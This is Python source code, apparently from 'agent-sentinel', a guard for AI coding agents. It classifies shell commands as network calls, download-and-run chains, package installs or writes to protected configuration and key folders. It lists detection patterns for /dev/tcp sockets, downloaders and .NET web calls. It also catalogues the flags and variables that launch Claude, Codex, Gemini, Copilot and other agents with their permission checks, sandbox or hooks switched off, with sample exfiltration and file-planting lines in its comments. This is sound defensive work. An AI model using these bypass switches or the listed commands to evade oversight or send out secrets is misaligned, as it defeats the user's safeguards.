_DATABASE_CLIENTS = frozenset({"psql", "pg_dump", "pg_dumpall", "pg_restore", "mysql", "mysqldump", "mariadb",
                               "mariadb-dump", "redis-cli", "valkey-cli", "mongosh", "mongo", "mongodump",
                               "mongoexport", "mongorestore", "mongoimport", "clickhouse-client"})
_DATABASE_URL = LazyPattern(r"^[A-Za-z][A-Za-z0-9+.-]*://(?:[^/@\s]*@)?(\[[^\]]*\]|[^/:?#\s]*)")
_DATABASE_HERE = LazyPattern(r"(?:localhost|127(?:\.\d{1,3}){3}|::1|\[::1\]|0\.0\.0\.0|)", re.IGNORECASE)


def _sends_out(program: str, words: list[str]) -> str | None:
    """Why a line of one of the programs above is a network call, if it is (_SENDING_SUBCOMMANDS and after)."""
    wanted = _SENDING_SUBCOMMANDS.get(program)
    if wanted:
        given = [word.lower() for word in _positional(words, _SENDING_OPTIONS_WITH_VALUE)[:3]]
        for sequence in wanted:
            if tuple(given[:len(sequence)]) == sequence:
                return f"'{program} {' '.join(sequence)}'"
    if program in ("gpg", "gpg2"):
        for word in words:
            if word.lower().partition("=")[0] in _GPG_KEY_SERVER:
                return f"'{program} {word.lower().partition('=')[0]}'"
    if program in _DATABASE_CLIENTS:
        host = _database_host(words)
        if host:
            return f"program '{program}' with the host '{_shortened(host)}'"
    if _PYTHONS.fullmatch(program):
        module = _python_module(words)
        if module and module[0] in _PYTHON_NETWORK_MODULES:
            return f"'{program} -m {module[0]}'"
    return None


def _database_host(words: list[str]) -> str | None:
    """The other machine a database client's line names, if it names one."""
    for at, word in enumerate(words):
        host = None
        if word in ("-h", "--host") and at + 1 < len(words):
            host = words[at + 1]
        elif word.startswith("--host="):
            host = word[len("--host="):]
        elif word.startswith("-h") and not word.startswith("--") and len(word) > 2:
            host = word[2:]
        else:
            url = _DATABASE_URL.match(word)
            host = url.group(1) if url else None
            if url is None:
                continue
        if host is not None and not host.startswith(("/", ".")) and not _DATABASE_HERE.fullmatch(host):
            return host
    return None
# Of those, the ones that reach another machine only when the line gives them one to reach. A copy
# between two paths of this machine is a copy, not a network call, and reading it as one made the strict
# template refuse an everyday backup with no way to approve it.
#   * rsync and scp copy locally unless a word names a remote host, which is what their own syntax says:
#     [user@]host:path, host::module, or a scheme such as rsync:// or ssh://.
#   * ssh and sftp log in to the host written as their first word that is not an option, so a line that
#     gives them nothing but options reaches nothing (ssh, ssh -V, sftp --help).
# A word that could be either counts as remote, as it did before: rsync itself reads "C:\\src" as the
# host "C". Everything else in the table above stays as it was, named by the program alone: nc listens
# on a port, dig with no argument asks the root servers, and curl and wget exist to fetch - this reader
# flags more than what would do harm, so "alias x=curl" is network whether x is used or not, and a curl
# given a "file:" URL is network too.
_LOCAL_UNLESS_REMOTE = frozenset({"rsync", "scp"})
_NEEDS_SOMETHING_TO_REACH = frozenset({"ssh", "sftp"})
# A word that names another machine: a scheme, "host:path" (a colon before any separator, as rsync and
# scp read it), rsync's "host::module", or a UNC path, which names a share of another machine.
_REMOTE_WORD = LazyPattern(r"^[A-Za-z][A-Za-z0-9+.-]*://|^[^\s\\/:]*:|::|^\\\\[^\\]|^//[^/]")
# The git subcommands whose first word after them is the repository they work against, and the paths of
# this machine it may be: git copies locally for those (git clone ../other-repo, git push /srv/mirror
# main). A remote's NAME ("origin") says nothing about where it points, a UNC path names another
# machine's share, and anything with a ":" in it may be an scp-style remote, so all three stay network
# calls. The other network subcommands ("git send-email ./p.patch") are not read this way.
_GIT_REMOTE_FIRST = frozenset({"clone", "fetch", "pull", "push", "ls-remote"})
_LOCAL_GIT_PATH = LazyPattern(r"^(\.{1,2}([\\/]|$)|[\\/](?![\\/])|~[\\/])[^:]*$")
# Programs that open what they are given in a browser or a mail client: given a URL, they send a request
# that carries whatever its path and query hold (explorer https://x/?q=<secret>).
_URL_OPENERS = frozenset({
    "invoke-item", "ii", "explorer", "xdg-open", "open", "wslview", "sensible-browser", "x-www-browser",
    "www-browser", "gio", "kde-open", "gnome-open", "rundll32", "msedge", "chrome", "firefox", "brave", "iexplore",
})
_URL_WORD = LazyPattern(r"([A-Za-z][A-Za-z0-9+.-]*://|mailto:)", re.IGNORECASE)
# A URL that names this machine's own file system, which a fetching program reads without a request.
_LOCAL_URL = LazyPattern(r"file:", re.IGNORECASE)


# Windows programs that fetch from, or send a file to, a URL they are given (LOLBAS' Certreq and Msiexec
# pages, read 2026-12-04: "CertReq -Post -config {REMOTEURL} ...", "msiexec /q /i {REMOTEURL}", "msiexec /i
# x.msi TRANSFORMS="{REMOTEURL:.mst}""; that site shows no licence, so only the idea is taken). Given no
# URL, they work on this machine ("msiexec /i setup.msi", "certreq -new req.inf out.req").
_URL_SENDERS = frozenset({"certreq", "msiexec"})
# A URL as a word, or as the value after an "=" or a ":" in one (TRANSFORMS=https://..., /i:https://...),
# that is not a file: URL.
_GIVEN_URL = LazyPattern(r"(?:^|[=:])(?!file:)[A-Za-z][A-Za-z0-9+.-]*://", re.IGNORECASE)
# A path to another machine's share: \\host\share, and //host/share, which Windows takes for the same.
# Windows opens it over SMB or WebDAV for any program that is given it, so \\host\share is network
# whatever the program and the shell are. The device and long-path forms (\\.\, \\?\) and the names of
# this machine and of WSL's own file system are not another machine; the device form of a share is one
# (\\?\UNC\host\share, \\.\UNC\host\share, and the same with "/").
_SHARE_PATH = LazyPattern(r"(\\\\|//)(?:[.?][\\/][Uu][Nn][Cc][\\/])?([A-Za-z0-9._$@-]+)[\\/][^\\/\s]")
# A value stuck to a one-dash option, where it begins like a share: tar -cf//host/share/x, sort -o//host/s/out.
_STUCK_SHARE = LazyPattern(r"-[A-Za-z0-9]+(?=//|\\\\)")
_THIS_MACHINE = frozenset({".", "localhost", "127.0.0.1", "wsl$", "wsl.localhost"})
# A Bash word that begins with "//" is a share wherever Git Bash's own programs are given it: their runtime
# opens //host/share over SMB as Windows does (sort -o //host/s/out, mkdir //host/s/x), and a program the
# reader does not know may be one of them. It counts in the words of every program but these, and in every
# word of every program in PowerShell. (POSIX leaves a leading "//" to the system, and Linux reads it as "/".)
# Build tools that read a word starting with "//" as a target of their own and never as a path, in every
# shell: Bazel (and bazelisk), Buck, Pants and Please ("bazel build //src/main:app"), and since 0.13.0
# ibazel, buildozer and gn ("gn desc out/Default //chrome/browser:browser").
_LABEL_PROGRAMS = frozenset({"bazel", "bazelisk", "buck", "buck2", "pants", "plz", "ibazel", "buildozer", "gn"})
# Programs given a name that starts with "//" in a language or a store of their own, in every shell: an
# XPath expression (xmllint --xpath '//project/version', xmlstarlet sel -v, xpath -e) and a Perforce depot
# path (p4 sync //depot/main/...). 0.12.0 asked about each of these as a share.
_EXPRESSION_PROGRAMS = frozenset({"xmllint", "xmlstarlet", "xpath", "p4"})
# Programs that hand the paths they are given to a Linux system of their own (a container, the machine that
# runs it, a pod), which Git Bash users write with "//" to keep Git Bash from turning them into Windows
# paths: "docker run -v //c/Users/me/project:/app", "-v //var/run/docker.sock:...", "docker exec c //bin/sh".
# Only the "//" form is left to them; \\host\share counts everywhere.
_CONTAINER_PROGRAMS = frozenset({"docker", "docker-compose", "podman", "nerdctl", "kubectl"})
# Programs given the name of something on a device or a service of their own, written with "//" for the same
# reason: adb's paths on the phone (adb push app.apk //sdcard/Download/), AWS log groups and parameters
# (aws logs tail //aws/lambda/my-fn), Azure scopes (az ... --scope //subscriptions/...) and Vault paths.
_REMOTE_NAME_PROGRAMS = frozenset({"adb", "aws", "az", "vault"})
# Programs that only print their words: "echo //cdn.example/lib.js" opens nothing.
_PRINTERS = frozenset({"echo", "printf"})
# The programs whose words in the "//" form are never read as a share, and those left out in Bash only.
_NEVER_GIVEN_A_SHARE = _LABEL_PROGRAMS | _EXPRESSION_PROGRAMS
_NOT_GIVEN_A_SHARE_IN_BASH = _CONTAINER_PROGRAMS | _REMOTE_NAME_PROGRAMS | _PRINTERS


def _on_another_machine(word: str, slashes: bool = True) -> bool:
    """Whether a word is a path to a share of another machine (_SHARE_PATH); the //host/share form only
    when `slashes` is true."""
    found = _SHARE_PATH.match(word)
    return (found is not None and (slashes or found.group(1) == "\\\\")
            and found.group(2).lower() not in _THIS_MACHINE)


def _share_texts(word: str) -> Iterator[str]:
    """The texts of a word that may each be a path: the word itself, the value after its "=" (dd
    if=//host/s/x, sort --output=//host/s/out) and a value stuck to a one-dash option (tar -cf//host/s/x)."""
    yield word
    if "=" in word:
        yield word.partition("=")[2]
    stuck = _STUCK_SHARE.match(word)
    if stuck is not None:
        yield word[stuck.end():]


def _opens_url(word: str) -> bool:
    """True for a URL a browser or mail client sends a request for (not a file: URL)."""
    return bool(_URL_WORD.match(word)) and not word.lower().startswith("file:")
# Programs that download, for "a download piped to a shell".
_DOWNLOADERS = frozenset({"curl", "wget", "wget2", "aria2c", "iwr", "irm", "invoke-webrequest", "invoke-restmethod",
                          "http", "https", "xh", "certutil", "bitsadmin"})
# Programs that run the text they are given (on stdin, or as a file a substitution names).
_INTERPRETERS = _POSIX_SHELLS | _POWERSHELLS | frozenset({
    "python", "python3", "py", "node", "deno", "bun", "perl", "ruby", "php", "lua", "iex", "invoke-expression",
    "cmd", "source", ".",
})
_GIT_NETWORK = frozenset({"push", "clone", "fetch", "pull", "ls-remote", "send-email", "request-pull"})
_GIT_OPTIONS_WITH_VALUE = frozenset({"-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path"})
# Package managers: the subcommands that install or run a package.
_PACKAGE_INSTALL = {
    "npm": frozenset({"install", "i", "in", "ins", "inst", "add", "ci", "clean-install", "install-test", "it",
                      "exec", "x", "create", "install-ci-test", "cit"}),
    "pnpm": frozenset({"install", "i", "add", "dlx", "create", "install-test", "it"}),
    "yarn": frozenset({"install", "add", "dlx", "create"}),
    "bun": frozenset({"install", "i", "add", "x", "create"}),
    "cnpm": frozenset({"install", "i", "add"}),
    "pip": frozenset({"install", "download"}),
    "pipx": frozenset({"run", "install", "inject", "upgrade"}),
    "gem": frozenset({"install"}),
    "cargo": frozenset({"install"}),
    "go": frozenset({"install", "get"}),
    "brew": frozenset({"install", "reinstall", "tap"}),
    "apt": frozenset({"install"}),
    "apt-get": frozenset({"install"}),
    "winget": frozenset({"install"}),
    "choco": frozenset({"install"}),
    "scoop": frozenset({"install"}),
    "conda": frozenset({"install", "create"}),
    "mamba": frozenset({"install", "create"}),
    # 0.58: PHP's and Python's project managers, where they add a package from a registry. Installing what a
    # lock file already names (composer install, poetry install) stays ordinary, as uv sync does.
    "composer": frozenset({"require", "create-project", "global"}),
    "poetry": frozenset({"add"}),
}
_PACKAGE_OPTIONS_WITH_VALUE = frozenset({"--prefix", "-C", "--dir", "--cwd", "-w", "--workspace", "--filter", "-F",
                                         "--registry"})
_RUNNERS = frozenset({"npx", "pnpx", "bunx", "uvx", "iex", "invoke-expression", "install-package", "install-module",
                      "install-script"})
_PYTHONS = LazyPattern(r"(python|py)([0-9.]*|w)")
_PIPS = LazyPattern(r"pip[0-9.]*")
# python -m <module> for these runs that package manager.
_PYTHON_PACKAGE_MODULES = LazyPattern(r"(pip[0-9.]*|pipx|uv)")
# deno subcommands that run or install code; run, compile and cache count when they name a remote module.
_DENO_INSTALL = frozenset({"install", "i", "add", "x"})
_DENO_RUN = frozenset({"run", "compile", "cache", "bundle", "test", "eval"})
_REMOTE_MODULE = LazyPattern(r"(https?|npm|jsr):", re.IGNORECASE)
# Programs that give a folder or a file a second name: cmd's mklink, which makes a link where its first
# path is, as ln does (a hard link, /h, and a junction, /j, need no administrator), and the ones that
# put a drive letter or another folder onto a folder - subst, PowerShell's New-PSDrive (ndr, and mount
# there), New-SmbMapping, and mount, which binds one folder onto another ("net use" is _net_maps_a_drive).
# After "subst X: <folder>" a write to X:\file names nothing a rule could tell it by, so one of these
# given a protected FOLDER counts as a write to it, also where only some of the folder's entries are
# protected (.git, .vscode): the second name reaches all of them (_gives_a_second_name).
_SECOND_NAMERS = frozenset({"mklink", "subst", "new-psdrive", "ndr", "mount", "new-smbmapping"})
_PROGRAM_WRITERS = _SECOND_NAMERS | frozenset({
    "tee", "cp", "mv", "ln", "install", "touch", "truncate", "rm", "unlink", "dd", "chmod", "chown", "rsync",
    "set-content", "sc", "add-content", "ac", "out-file", "new-item", "ni", "copy-item", "copy", "cpi", "move-item",
    "move", "mi", "remove-item", "ri", "del", "erase", "rename-item", "ren", "rename", "rni", "set-itemproperty",
    "tee-object", "export-csv", "export-clixml", "xcopy", "robocopy",
    # Programs that unpack or patch files into a folder they are given: unzip x.zip -d .claude (tar when it extracts).
    "unzip", "7z", "7za", "expand-archive", "patch",
    # Windows' own tools that copy, unpack or replace a file where they are told to: esentutl /y a /d b,
    # replace a folder, expand and extrac32 out of a cabinet.
    "esentutl", "replace", "expand", "extrac32",
    # sponge writes what it is piped to the file it names.
    "sponge",
    # The editors of a terminal, which an agent runs with the commands to carry out (vim -c wq x, ex -sc x,
    # ed -s x): one given a protected file is there to change it. Only reading a file with one counts as
    # well, which is more than would do harm; cat, less and the other readers take no class.
    "vi", "vim", "nvim", "ex", "ed", "nano", "emacs",
})
# Programs that rename a file where it is: cmd's ren and rename, PowerShell's Rename-Item. The new name is
# given without a folder, so what such a rename writes is that name in the folder of the file it renames:
# "ren venv\Lib\site-packages\a.txt evil.pth" writes venv\Lib\site-packages\evil.pth (_renamed_to).
_RENAMERS = frozenset({"ren", "rename", "rename-item", "rni"})
_MAX_RENAMED = 8  # words of one rename put together each way (a rename has two)
# Programs that write the text they are given (from the command line or its pipe) to the files they name.
_TEXT_WRITERS = frozenset({"tee", "tee-object", "set-content", "sc", "add-content", "ac", "out-file", "sponge"})


class _Switch(NamedTuple):
    """An option that starts an agent program with its checks off (_AgentProgram.switches)."""

    names: tuple[str, ...]  # every spelling: a long one in lowercase ("--sandbox"), a short one ("-s")
    # The values that switch the checks off, in lowercase; () for an option that takes no value. Any other
    # value leaves them on ("--permission-mode plan", "-s read-only").
    values: tuple[str, ...] = ()


class _AgentVariable(NamedTuple):
    """A variable that, set for an agent program, starts it with its checks off or with another folder of
    settings (_AgentProgram.variables)."""

    name: str  # in capitals, as the program reads it
    # The program's own folder in the home folder (".claude"), for a variable that names the folder the
    # program keeps its settings and hooks in: the variable counts where it names another folder
    # (_keeps_the_agent_folder). "" for a variable that counts whatever it is set to.
    folder: str = ""


class _AgentProgram(NamedTuple):
    """An agent program, and the commands of it that change what an agent loads (_AGENT_PROGRAMS)."""

    changing: frozenset[tuple[str, ...]]  # the subcommands, each as its words in lowercase: ("plugin", "install")
    # The options that load a plugin or MCP servers for the run they start, or put other settings in the
    # place of the program's own. A long one is compared without case, a short one ("-c") exactly.
    options: tuple[str, ...] = ()
    confirmed: str = ""  # where the forms were read, and on which day
    # The options and the variables that start the program with its checks off: its hooks, its questions,
    # its sandbox or its folder trust (_switched_off, _agent_variables_set), and where they were read.
    switches: tuple[_Switch, ...] = ()
    variables: tuple[_AgentVariable, ...] = ()
    switches_confirmed: str = ""


def _subcommands(groups: Iterable[str], names: str) -> frozenset[tuple[str, ...]]:
    """Each group (a word, or words with blanks between them) with each of the names after it."""
    return frozenset((*group.split(), name) for group in groups for name in names.split())


# Agent programs whose own commands change what an agent loads, with no file in the line the reader
# could tell it by: a plugin (hooks, skills, MCP servers, programs on the PATH of the shell tool), an
# extension or a skill installed, enabled, switched off or removed; an MCP server added or removed; a
# plugin or a set of MCP servers loaded for one run by an option; the program's settings replaced or
# overridden for one run by an option (claude --settings, which takes a file or the settings themselves
# and can switch every hook off; --setting-sources, which leaves out the files hooks are installed in;
# codex -c and --config, which set any key of its config.toml: a server to start, hooks switched off;
# codex --enable and --disable, which its reference says translate to -c features.<name>=true or false).
# "codex features enable" and "disable" write a feature flag into $CODEX_HOME/config.toml for every later
# session. The options and subcommands above were read again in both programs' command-line references on
# 2026-12-11, and the "confirmed" texts below say so. Each is config_write. Only what the
# program's own documentation shows is listed, with where it was read and when; the subcommands that
# only read (list, get, details, validate, --version) and those about a sign-in (login, logout) are
# left out, and so is everything the pages did not show. Aliases are listed as the pages give them
# ("claude plugins" for "claude plugin"; i, remove, rm, autoremove).
# Not confirmed, so not listed: cursor-agent (its documentation address answered with a redirect to
# another site on 2026-12-03) and "gh copilot" (gh is a network program whatever it is given).
#
# Since 0.15, the options and variables that start an agent program with its checks off are config_write
# too (_switched_off, _agent_variables_set): the program then runs without the hooks agent-sentinel installed
# for it (claude --bare, which skips "auto-discovery of your hooks"; a variable that moves the folder its
# hooks are kept in), without asking before a tool call (--dangerously-skip-permissions, codex --yolo,
# gemini --approval-mode yolo, copilot --allow-all), without its sandbox (codex -s danger-full-access) or
# trusting a folder it would ask about (gemini --skip-trust, codex exec --trust). Each is read as its program's
# page shows it, on the day given in switches_confirmed; an option a page did not show is not listed (qwen -y,
# which Qwen Code's table gives no alias; grok's variables; Codex's OPENAI_BASE_URL, which no page read names).
# codex --ignore-user-config leaves out "$CODEX_HOME/config.toml", where Codex keeps the approval of the hooks
# the user trusted (codex_config.py); that it then skips those hooks is inferred, not read. grok
# --always-approve leaves Grok Build's PreToolUse hooks on (its page says so) and is listed for the
# questions it skips. A plain run of an agent (claude -p, codex exec, gemini -p) is not one of these, on
# purpose: SECURITY.md says what that leaves open.
_CLAUDE_SWITCHES = ("https://code.claude.com/docs/en/cli-reference https://code.claude.com/docs/en/env-vars "
                    "(read 2026-12-10)")
_CODEX_SWITCHES = ("https://learn.chatgpt.com/docs/cli/reference.md (the options) "
                   "https://learn.chatgpt.com/docs/config-file/config-reference (\"User-level configuration lives "
                   "in ~/.codex/config.toml\", $CODEX_HOME) (read 2026-12-10)")
_GEMINI_SWITCHES = ("https://github.com/google-gemini/gemini-cli/blob/main/docs/cli/cli-reference.md (the options) "
                    "https://geminicli.com/docs/reference/configuration/ (the variables) (read 2026-12-10)")
_QWEN_SWITCHES = ("https://qwenlm.github.io/qwen-code-docs/en/users/configuration/settings/ (--yolo, "
                  "--approval-mode, QWEN_HOME, QWEN_CODE_SAFE_MODE) "
                  "https://github.com/QwenLM/qwen-code/blob/main/docs/users/features/hooks.md (--bare and "
                  "--safe-mode turn hooks off; QWEN_CODE_SIMPLE as qwen_config.SWITCH_VARIABLES reads it) "
                  "(read 2026-12-10)")
_COPILOT_SWITCHES = ("https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-command-reference "
                     "its command-line options and environment variables (read 2026-12-10)")
_GROK_SWITCHES = "https://docs.grok.com/build/features/permissions.md its Always-approve row (read 2026-12-10)"
_AGENT_PROGRAMS = {
    "claude": _AgentProgram(
        _subcommands(("plugin", "plugins"),
                     "install i uninstall remove rm enable disable update configure prune autoremove")
        | _subcommands(("plugin marketplace", "plugins marketplace"), "add remove rm update")
        | _subcommands(("mcp",), "add add-json add-from-claude-desktop remove"),
        ("--plugin-dir", "--plugin-url", "--mcp-config", "--settings", "--setting-sources"),
        "https://code.claude.com/docs/en/plugins/cli-reference https://code.claude.com/docs/en/cli-reference "
        "https://code.claude.com/docs/en/mcp (read 2026-12-03); the cli-reference's rows for --plugin-dir, "
        "--plugin-url, --mcp-config, --settings and --setting-sources (read 2026-12-11)",
        (_Switch(("--bare",)), _Switch(("--safe-mode",)), _Switch(("--dangerously-skip-permissions",)),
         _Switch(("--allow-dangerously-skip-permissions",)),
         _Switch(("--permission-mode",), ("bypasspermissions", "auto"))),
        (_AgentVariable("CLAUDE_CODE_SIMPLE"), _AgentVariable("CLAUDE_CODE_SAFE_MODE"),
         _AgentVariable("ANTHROPIC_BASE_URL"), _AgentVariable("CLAUDE_CONFIG_DIR", ".claude")),
        _CLAUDE_SWITCHES,
    ),
    "codex": _AgentProgram(
        _subcommands(("mcp",), "add remove") | _subcommands(("features",), "enable disable"),
        ("-c", "--config", "--enable", "--disable"),
        "https://raw.githubusercontent.com/openai/codex/main/codex-rs/cli/src/mcp_cmd.rs the program's own "
        "source: add writes ~/.codex/config.toml (read 2026-12-03); "
        "https://learn.chatgpt.com/docs/developer-commands?surface=cli (where developers.openai.com/codex/cli/"
        "reference now leads) its rows for --config, -c, --enable, --disable and codex features (read 2026-12-11)",
        (_Switch(("--dangerously-bypass-approvals-and-sandbox", "--yolo")),
         _Switch(("--sandbox", "-s"), ("danger-full-access",)), _Switch(("--ask-for-approval", "-a"), ("never",)),
         _Switch(("--dangerously-bypass-hook-trust",)), _Switch(("--trust",)), _Switch(("--ignore-user-config",))),
        (_AgentVariable("CODEX_HOME", ".codex"),),
        _CODEX_SWITCHES,
    ),
    "gemini": _AgentProgram(
        _subcommands(("mcp",), "add remove enable disable")
        | _subcommands(("extensions",), "install uninstall update enable disable link config")
        | _subcommands(("skills",), "install link uninstall enable disable"),
        (),
        "https://github.com/google-gemini/gemini-cli/blob/main/docs/cli/cli-reference.md and "
        "docs/tools/mcp-server.md, docs/extensions/reference.md there (read 2026-12-03)",
        (_Switch(("--yolo", "-y")), _Switch(("--approval-mode",), ("yolo",)), _Switch(("--skip-trust",))),
        # GEMINI_CLI_HOME is "the root directory for Gemini CLI's user-level configuration": what its default
        # is the page does not say, so every value counts.
        (_AgentVariable("GEMINI_CLI_TRUST_WORKSPACE"), _AgentVariable("GEMINI_CLI_HOME")),
        _GEMINI_SWITCHES,
    ),
    "qwen": _AgentProgram(
        _subcommands(("extensions",), "install uninstall update enable disable link")
        | _subcommands(("mcp",), "add remove"),
        (), "https://qwenlm.github.io/qwen-code-docs/en/users/extension/introduction/ (extensions install, link, "
        "uninstall, enable, disable, update) and users/features/mcp/ there (mcp add and remove) (read 2026-12-16)",
        (_Switch(("--yolo",)), _Switch(("--approval-mode",), ("yolo",)), _Switch(("--bare",)),
         _Switch(("--safe-mode",))),
        (_AgentVariable("QWEN_CODE_SIMPLE"), _AgentVariable("QWEN_CODE_SAFE_MODE"),
         _AgentVariable("QWEN_HOME", ".qwen")),
        _QWEN_SWITCHES,
    ),
    "copilot": _AgentProgram(
        _subcommands(("plugin", "plugins"), "install add uninstall remove rm update enable disable")
        | _subcommands(("plugin marketplace", "plugins marketplace"), "add update refresh remove")
        | _subcommands(("mcp",), "add") | _subcommands(("skill",), "add remove enable disable"),
        (), "https://docs.github.com/en/copilot/reference/copilot-cli-reference/cli-plugin-reference (the plugin "
        "and marketplace subcommands, copilot mcp add, copilot skill add) and cli-command-reference (\"copilot "
        "skill\": list, add, remove, enable, and disable) (read 2026-12-16)",
        (_Switch(("--allow-all-tools",)), _Switch(("--allow-all-paths",)), _Switch(("--allow-all-urls",)),
         _Switch(("--allow-all",)), _Switch(("--yolo",)), _Switch(("--trust-folder",))),
        (_AgentVariable("COPILOT_ALLOW_ALL"), _AgentVariable("COPILOT_HOME", ".copilot")),
        _COPILOT_SWITCHES,
    ),
    "grok": _AgentProgram(frozenset(), (), _GROK_SWITCHES, (_Switch(("--always-approve",)),), (), _GROK_SWITCHES),
    # Antigravity's command-line program. Its skills are files (.agents/skills, read by the folder rules).
    "agy": _AgentProgram(
        _subcommands(("plugin", "plugins"), "install uninstall enable disable import")
        | _subcommands(("mcp",), "add remove enable disable"),
        (),
        "https://antigravity.google/docs/cli/reference/ https://antigravity.google/docs/plugins/ "
        "https://antigravity.google/docs/mcp/ (read 2026-12-16)",
    ),
    # agent-sentinel's own commands that only a person may give: allow-once (0.15.0) lets a call it refused run
    # once, release (after 0.72) gives the agent a result the proxy withheld, resume (0.17.0) lifts
    # agent-sentinel stop. stop itself only tightens, and stays ordinary. Since 0.45
    # the commands that take the guard out or put another policy in its place count too: hook install and
    # uninstall, wrap and unwrap, and the pins commands that accept, forget or renew what a server was pinned
    # to. "python -m agent_sentinel" is the same program (_as_agent_sentinel). What only reads or tightens
    # (check, test, validate, explain, scan, scan-repo, trust, capabilities, doctor, report, audit, stop, pins
    # list/show/diff) is not: what scan-repo writes (--report, --write-base) is a new file, never one that is there.
    "agent-sentinel": _AgentProgram(
        frozenset({("allow-once",), ("release",), ("resume",), ("hook", "install"), ("hook", "uninstall"), ("wrap",),
                   ("unwrap",), ("pins", "accept"), ("pins", "forget"), ("pins", "renew")}), (),
        "https://github.com/FarooqAzamdogar/agent-sentinel this project's own commands, agent_sentinel/"
        "cli_allow_once.py, cli_resume.py, cli_hook.py, cli_wrap.py, cli_unwrap.py and cli_pins.py (read "
        "2026-12-12)",
    ),
}
# The names agent-sentinel is installed under, as a package manager compares them (lowercase, "-" for "_"
# and "."): taking the package out takes the hooks' program away (_guard_removed).
_OWN_PACKAGES = frozenset({"agent-sentinel", "agent-sentinel-mcp"})
_OWN_MODULES = frozenset({"agent_sentinel", "agent_sentinel.__main__"})
_UNINSTALL_WORDS = frozenset({"uninstall", "remove", "rm"})
# The variables of those programs, by their name in lowercase: the program and the variable.
_AGENT_VARIABLES = {variable.name.lower(): (program, variable)
                    for program, entry in _AGENT_PROGRAMS.items() for variable in entry.variables}
# Every start of one of those subcommands, so that a line is read once whatever it holds.
_AGENT_SUBCOMMAND_STARTS = {
    program: frozenset(path[:length] for path in entry.changing for length in range(1, len(path)))
    for program, entry in _AGENT_PROGRAMS.items()
}
# Programs that change the folder later commands of the line run in.
_CD_PROGRAMS =frozenset({"cd", "chdir", "pushd", "set-location", "sl", "push-location"})
# Folders that hold an agent's or a tool's configuration, git's hooks and settings, or keys: a command
# line that changes into one and then writes may write a file there by a plain relative name. The name
# may have an NTFS stream after it, which Windows opens as the folder itself (templates.FOLDER_STREAM).
_PROTECTED_FOLDER = LazyPattern(
    r"(^|[\\/:])\.(git|github|vscode|cursor|claude|codeium|gemini|windsurf|codex|copilot|agent-sentinel|agents|"
    r"claude-plugin|codex-plugin|cursor-plugin|plugin|qwen|factory|junie|devin|grok|config" + FOLDER_STREAM
    + r"[\\/]git)" + FOLDER_STREAM + r"([\\/]|$)"
    r"|(^|[\\/])\.[^\\/]*[*?\[]",  # a hidden folder spelled with a wildcard (cd .cl*)
    re.IGNORECASE,
)
# Programs that only read (with no redirection), after a change into such a folder.
_READ_ONLY_PROGRAMS = frozenset({
    "cd", "chdir", "pushd", "popd", "set-location", "sl", "push-location", "pop-location", "ls", "dir", "pwd",
    "cat", "type", "head", "tail", "less", "more", "grep", "egrep", "fgrep", "rg", "wc", "stat", "file", "tree",
    "echo", "printf", "true", "false", "test", "[", "[[", "which", "where", "whoami", "date", "basename",
    "dirname", "realpath", "readlink", "du", "df", "diff", "cmp", "jq", "sha256sum", "sha1sum", "md5sum", "cksum",
    "exit", "get-childitem", "gci", "get-content", "gc", "get-item", "gi", "select-string", "sls", "test-path",
    "resolve-path", "rvpa", "get-location", "gl", "write-output", "write", "write-host", "measure-object",
    "measure", "select-object", "select", "where-object", "?", "sort-object", "format-list", "fl", "format-table",
    "ft", "out-string", "out-host", "out-null", "convertfrom-json", "convertto-json", "get-filehash",
    "get-itemproperty", "gp", "get-acl", "foreach-object", "%",
})
_GIT_READ_ONLY = frozenset({"status", "log", "diff", "show", "blame", "grep", "ls-files", "rev-parse", "describe",
                            "shortlog", "cat-file", "ls-tree"})
# Redirection targets that are not files: discarded output, or the terminal.
_NOT_FILES = frozenset({"/dev/null", "nul", "$null", "/dev/stdout", "/dev/stderr", "/dev/tty", "con"})
# .NET file writes in PowerShell words: [IO.File]::WriteAllText(...), [IO.File]::Copy(...), a StreamWriter.
_DOTNET_WRITE = LazyPattern(
    r"::(write\w*|append\w*|create\w*|copy|move|replace|open|openwrite)\b|streamwriter|filestream",
    re.IGNORECASE,
)
# The PowerShell profile, which PowerShell runs at every start: $PROFILE, $PROFILE.CurrentUserAllHosts ...
_PROFILE_VARIABLE = LazyPattern(r"\$\{?profile\b", re.IGNORECASE)
# Bash opens a network connection for a redirection to /dev/tcp/<host>/<port> or /dev/udp/<host>/<port>.
_DEV_SOCKET = LazyPattern(r"(?:^|[<>&])/dev/(?:tcp|udp)/([^/\s]*)")
_ROUNDABOUT_PATH = LazyPattern(ROUNDABOUT_PATH_PATTERN)
_IN_PLACE_EDITORS = frozenset({"sed", "perl", "ruby"})
_ENV_LISTERS = frozenset({"get-childitem", "gci", "dir", "ls", "get-item", "gi", "get-content", "gc", "cat", "type"})
# .NET calls in PowerShell words.
_DOTNET_NETWORK = LazyPattern(
    r"net\.webclient|httpclient|downloadstring|downloadfile|downloaddata|uploadstring|uploadfile|uploaddata|"
    r"uploadvalues|net\.sockets|\[(system\.)?net\.dns\]|webrequest\]::create",
    re.IGNORECASE,
)
_DOTNET_DECODE = LazyPattern(r"frombase64string", re.IGNORECASE)
_DOTNET_ENVIRONMENT = LazyPattern(r"\[(system\.)?environment\]::getenvironmentvariables", re.IGNORECASE)

# ---- what this module protects -------------------------------------------------------------------------
#
# ONE declaration of what the product protects, and every test below is worked out from it: whether a
# word a command WRITES to is protected (_PROTECTED_TARGET), whether a word it READS is
# (_SECRET_WORD), whether a part after a protected folder may be one of that folder's entries
# (_PROTECTED_ENTRIES, _may_be_protected_entry), and whether a path spells out a protected name after a
# part the shell searches (_PROTECTED_AFTER_A_SEARCH, _a_protected_name_after). Each of those used to
# carry a list of its own, the lists did not agree, and a name added to one was missing from the next.
# A test generates every spelling of every name here and holds the four in step (tests/test_commands.py).
#
# The text patterns the shipped policy templates carry (CREDENTIAL_PATTERN, AGENT_CONFIG_PATTERN,
# OWN_INSTALL_PATTERN) name the same files spelled out, and the same test checks that each name here is
# one of them.


class _Folder(NamedTuple):
    """A folder this module protects, and what inside it counts as protected."""

    name: str  # ".claude", ".git", ".ssh" ... and "site-packages"
    # The entries of it that hold configuration, keys or agent-sentinel's own files. Of a folder that is not
    # secret, they are the names of Python modules, each counted in every form Python imports it in.
    entries: tuple[str, ...] = ()
    whole: str = ""  # "": only those entries; "write": every entry, for a write; "both": for a read as well
    endings: tuple[str, ...] = ()  # an entry directly inside it whose name ENDS this way is protected too (".pth")
    # (the templates' own list of them, STARTUP_FILE_ENDINGS, which their pattern is built from)
